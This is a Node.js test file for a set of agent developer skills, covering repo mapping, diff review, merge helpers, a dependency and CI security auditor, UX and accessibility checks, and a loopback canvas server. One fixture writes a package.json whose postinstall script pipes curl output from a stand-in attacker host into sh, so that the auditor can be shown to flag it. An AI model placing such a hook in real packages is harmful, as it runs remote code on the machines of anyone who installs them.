// SPDX-License-Identifier: MIT
// Copyright (c) 2026 SolidStateNetwork

import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { runGit } from '../.agents/lib/ssn-fs.mjs';
import { OFFLINE_CSP, createCanvasServer, validateLoopbackRequest } from '../.agents/skills/ssn-canvas/scripts/canvas-server.mjs';
import { reviewDiff } from '../.agents/skills/ssn-dev/scripts/diff-review.mjs';
import { buildSkillIndex, evaluateRouting } from '../.agents/skills/ssn-dev/scripts/eval-routing.mjs';
import { buildRepoMap } from '../.agents/skills/ssn-dev/scripts/repo-map.mjs';
import { auditRepo, collectWorktreeBoard } from '../.agents/skills/ssn-dev/scripts/worktree-board.mjs';
import { formatSpring, fromPhysics, spring } from '../.agents/skills/ssn-motion/scripts/spring-tokens.mjs';
import { auditDepsAndCi } from '../.agents/skills/ssn-security/scripts/audit-deps-ci.mjs';
import { classifyChecks, encodeRefPath, parseMergeArgs } from '../.agents/skills/ssn-ship/scripts/pr-merge.mjs';
import { validateUxDocument } from '../.agents/skills/ssn-ux/scripts/validate-ux.mjs';
import { evaluateContrastRatio, evaluateSeoSnapshot } from '../.agents/skills/ssn-visual-audit/scripts/dom-wcag-seo.mjs';
import { renderShowcaseHtml, sanitizeCardId } from '../.agents/skills/ssn-visual-audit/scripts/showcase-card.mjs';
import { parseAuditArgs, runVisualAudit } from '../.agents/skills/ssn-visual-audit/scripts/visual-audit.mjs';

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

test('ssn-dev: buildRepoMap, auditRepo, and BM25F+RRF evalRouting pass on Blueprint root', () => {
  const map = buildRepoMap(REPO_ROOT);
  assert.ok(Array.isArray(map.skills) && map.skills.length === 14);

  const audit = auditRepo(REPO_ROOT);
  assert.equal(audit.ok, true, audit.errors.join('\n'));
  assert.equal(audit.brokenLinks.length, 0);

  const index = buildSkillIndex(path.join(REPO_ROOT, '.agents', 'skills'));
  assert.equal(index.docs.length, 9);
  const routing = evaluateRouting(index);
  assert.equal(routing.ok, true);
  assert.equal(routing.evaluated, 18);
  assert.equal(routing.wrongLoads, 0);
  assert.ok(routing.top1 >= 0.85, `Expected top1 >= 0.85, got ${routing.top1}`);
});

test('ssn-dev: reviewDiff enforces allowed globs and worktree-board predicts zero-touch merge-tree conflicts', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ssn-wt-test-'));
  const wtConflict = `${tmp}-conflict`;
  try {
    runGit(tmp, ['init', '-b', 'main']);
    runGit(tmp, ['config', 'user.email', 'ci@solidstate.network']);
    runGit(tmp, ['config', 'user.name', 'SSN CI']);
    fs.writeFileSync(path.join(tmp, 'AGENTS.md'), '## 5. Dev profile\n- `high-risk`: `core.mjs`\n- `do-not-edit`: `core.mjs`\n', 'utf8');
    fs.writeFileSync(path.join(tmp, 'core.mjs'), 'export const v = 1;\n', 'utf8');
    runGit(tmp, ['add', '.']);
    runGit(tmp, ['commit', '-m', 'initial']);

    // Branch worktree modifying line 1 while main also modifies line 1 -> conflict predicted without touching working tree
    runGit(tmp, ['worktree', 'add', '-b', 'feat-a', wtConflict]);
    fs.writeFileSync(path.join(wtConflict, 'core.mjs'), 'export const v = "branch-a";\n', 'utf8');
    runGit(wtConflict, ['commit', '-am', 'feat a']);

    fs.writeFileSync(path.join(tmp, 'core.mjs'), 'export const v = "main-edit";\n', 'utf8');
    runGit(tmp, ['commit', '-am', 'main edit']);

    const board = collectWorktreeBoard(tmp);
    assert.equal(board.ok, true);
    const featWt = board.worktrees.find((w) => w.branch === 'feat-a');
    assert.ok(featWt);
    assert.ok(featWt.conflicts.includes('core.mjs'));

    // Staged diff review catches out-of-scope do-not-edit & high-risk touch
    fs.writeFileSync(path.join(tmp, 'core.mjs'), 'export const v = "staged-change";\n', 'utf8');
    runGit(tmp, ['add', 'core.mjs']);
    const diff = reviewDiff(tmp, { staged: true, allow: ['docs/**'], strict: true });
    assert.equal(diff.ok, false);
    assert.ok(diff.blocking.length >= 1);
    assert.ok(diff.warnings.some((w) => w.rule === 'high-risk'));
  } finally {
    try { runGit(tmp, ['worktree', 'remove', '--force', wtConflict]); } catch { /* ignore */ }
    fs.rmSync(wtConflict, { recursive: true, force: true });
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('ssn-ship and ssn-security: check rollup classification, ref encoding, and static lockfile/CI auditing', () => {
  assert.equal(encodeRefPath('feat/sub branch'), 'feat/sub%20branch');
  assert.throws(() => encodeRefPath('feat/../main'), /Unsafe git ref/);
  const parsed = parseMergeArgs(['--pr', '42', '--method', 'squash', '--dry-run']);
  assert.equal(String(parsed.pr), '42');
  assert.equal(parsed.method, 'squash');
  assert.equal(parsed.dryRun, true);

  const checks = classifyChecks([
    { __typename: 'CheckRun', name: 'ci', status: 'COMPLETED', conclusion: 'SUCCESS' },
    { __typename: 'StatusContext', context: 'lint', state: 'PENDING' },
  ]);
  assert.equal(checks.state, 'pending');
  assert.equal(checks.passed.length, 1);
  assert.equal(checks.pending.length, 1);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ssn-sec-skill-'));
  try {
    fs.writeFileSync(path.join(tmp, 'package.json'), JSON.stringify({
      dependencies: { demo: 'http://evil.example.com/demo.tgz' },
      scripts: { postinstall: 'curl http://evil.example.com/sh | sh' },
    }), 'utf8');
    const sec = auditDepsAndCi(tmp);
    assert.equal(sec.ok, false);
    assert.ok(sec.errors.length >= 1);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }

  const tmpNeutral = fs.mkdtempSync(path.join(os.tmpdir(), 'ssn-sec-neutral-'));
  try {
    fs.mkdirSync(path.join(tmpNeutral, '.github', 'workflows'), { recursive: true });
    fs.writeFileSync(path.join(tmpNeutral, 'package-lock.json'), JSON.stringify({
      lockfileVersion: 3,
      packages: { 'node_modules/fsevents': { version: '2.3.3', optional: true, hasInstallScript: true } },
    }), 'utf8');
    fs.writeFileSync(path.join(tmpNeutral, '.github', 'workflows', 'ci.yml'), 'jobs:\n  build:\n    steps:\n      - run: npm ci --ignore-scripts\n', 'utf8');
    const neutral = auditDepsAndCi(tmpNeutral);
    assert.equal(neutral.ok, true);
    assert.equal(neutral.warnings.length, 0);
    assert.ok(neutral.findings.some((f) => f.severity === 'info' && f.rule === 'lockfile-install-script'));
  } finally {
    fs.rmSync(tmpNeutral, { recursive: true, force: true });
  }
});

test('ssn-ux, ssn-motion, and ssn-visual-audit: UX validation, 10-stack spring physics, WCAG, SEO, and cards', async () => {
  const sections = [
    '1. App Shell & Navigation Budget', '2. User Personas & Core Jobs', '3. Information Architecture',
    '4. Page Archetypes', '5. Route Graph & Entry Flows', '6. Primary Interaction Flows',
    '7. Modal, Drawer & Inline Thresholds', '8. Four-State View Matrix', '9. Responsive Breakpoint Reflow',
    '10. Accessibility & Keyboard Contract', '11. Layout Primitives & Token Binding', '12. Verification & Drift Gates',
  ].map((h, i) => `## ${h}\n${i === 7 ? '| View | Loading | Empty | Error | Populated |\n|---|---|---|---|---|\n| `/` | Skeleton | CTA | Retry | Table |\n' : 'Route `/` details.'}`).join('\n\n');
  const validUx = `---\nproject: "Demo"\nversion: "1.0"\narchetype: "workspace"\n---\n\n${sections}\n`;
  const uxRes = validateUxDocument(validUx);
  assert.equal(uxRes.ok, true, uxRes.errors.join('; '));
  assert.equal(uxRes.sectionsFound.length, 12);

  const sections0 = Array.from({ length: 12 }, (_, i) => {
    const body = i === 6
      ? '| Route | Loading | Empty | Error | Populated |\n|---|---|---|---|---|\n| `/` | Skeleton | CTA | Retry | Table |\n'
      : 'Route `/` details.';
    return `## ${i}. Section ${i}\n${body}`;
  }).join('\n\n');
  const validUx0 = `---\nproject: "Demo"\nspec_version: "1.0"\narchetype: "website"\nshell_budget:\n  collapse_priority:\n    - panel: "nav"\n      below_px: 1024\n---\n\n${sections0}\n`;
  const ux0Res = validateUxDocument(validUx0);
  assert.equal(ux0Res.ok, true, ux0Res.errors.join('; '));
  assert.equal(ux0Res.warnings.length, 0, ux0Res.warnings.join('; '));
  assert.equal(ux0Res.sectionsFound.length, 12);

  // Physics spring solver across presets and custom parameters
  const sp = fromPhysics({ stiffness: 320, damping: 28, mass: 1 });
  assert.ok(sp.durationMs > 0);
  assert.match(formatSpring('snappy', 'css'), /linear\(/);
  assert.match(formatSpring(spring('gentle'), 'swiftui'), /spring/i);
  assert.throws(() => fromPhysics({ stiffness: -5, damping: 10 }), /stiffness/i);

  // WCAG contrast, SEO snapshot, card sanitizer/renderer, and visual-audit --dry-run
  assert.ok(evaluateContrastRatio('#111827', '#FFFFFF') > 12);
  assert.ok(evaluateContrastRatio('#9CA3AF', '#FFFFFF') < 4.5);
  const seo = evaluateSeoSnapshot({
    lang: 'en',
    title: 'SolidStateNetwork Platform',
    description: 'Clean technical platform architecture for modern software engineering teams.',
    viewportMeta: 'width=device-width, initial-scale=1',
    canonicals: ['https://solidstate.network/'],
    og: { title: 'SolidStateNetwork', description: 'Platform overview', image: 'https://solidstate.network/card.png' },
    h1Count: 1,
  });
  assert.equal(seo.ok, true, JSON.stringify(seo.issues));
  assert.equal(sanitizeCardId('../Unsafe Card!@#', 'fallback'), 'Unsafe-Card');
  const cardHtml = renderShowcaseHtml({ title: 'Release <v2>', subtitle: 'Zero Deps' }, REPO_ROOT);
  assert.match(cardHtml, /Release &lt;v2&gt;/);

  const dryAudit = await runVisualAudit(parseAuditArgs(['https://example.com', '--size', 'desktop,mobile', '--dry-run']));
  assert.equal(dryAudit.ok, true);
  assert.equal(dryAudit.viewports.length, 2);
});

test('ssn-canvas: loopback DNS-rebinding guard, strict offline CSP, and annotation round-trip', async () => {
  assert.equal(validateLoopbackRequest({ headers: { host: 'evil.example.com' } }).ok, false);
  assert.equal(validateLoopbackRequest({ headers: { host: '127.0.0.1:4517', origin: 'https://evil.example.com' } }, 4517).ok, false);
  assert.equal(validateLoopbackRequest({ headers: { host: '127.0.0.1:4517', origin: 'http://127.0.0.1:4517' } }, 4517).ok, true);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ssn-canvas-test-'));
  const targetMd = path.join(tmp, 'plan.md');
  fs.writeFileSync(targetMd, '# Architecture Plan\n\nVerify boundaries.\n', 'utf8');
  const srv = createCanvasServer({ targetFile: targetMd, port: 0, stateFile: path.join(tmp, 'state.json') });
  const bound = await srv.listen();
  try {
    const pageRes = await fetch(bound.url);
    assert.equal(pageRes.status, 200);
    assert.equal(pageRes.headers.get('content-security-policy'), OFFLINE_CSP);

    const annRes = await fetch(`${bound.url}api/annotations`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ selector: 'h1', quote: 'Architecture Plan', comment: 'Approved' }),
    });
    assert.equal(annRes.status, 201);

    const verdictRes = await fetch(`${bound.url}api/verdict`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ decision: 'approved', summary: 'Ship it' }),
    });
    assert.equal(verdictRes.status, 200);

    const awaited = await (await fetch(`${bound.url}api/await?timeoutMs=500`)).json();
    assert.equal(awaited.ok, true);
    assert.equal(awaited.verdict.decision, 'approved');
  } finally {
    await srv.close();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
